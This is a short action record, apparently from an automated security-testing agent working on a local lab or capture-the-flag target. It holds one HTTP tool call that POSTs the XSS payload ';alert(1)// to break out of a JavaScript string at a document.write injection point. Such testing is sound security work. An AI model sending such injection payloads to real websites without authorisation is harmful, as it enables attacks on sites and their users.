# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 利用document.write拼接点注入纯符号JS代码触发alert(1)验证执行能力

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证';alert(1)//是否绕过过滤并触发JS执行","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Sorry","method":"POST","post-params":"name=';alert(1)//","redirect-times":3,"regexp-match":"(?i)(flag|alert)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"利用document.write拼接点注入纯符号JS代码触发alert(1)验证执行能力","identifier":"test_xss_via_js_string_breakout","next_movements":[{"id":"test_non_tag_xss_primitive","op":"doing"}]}
```

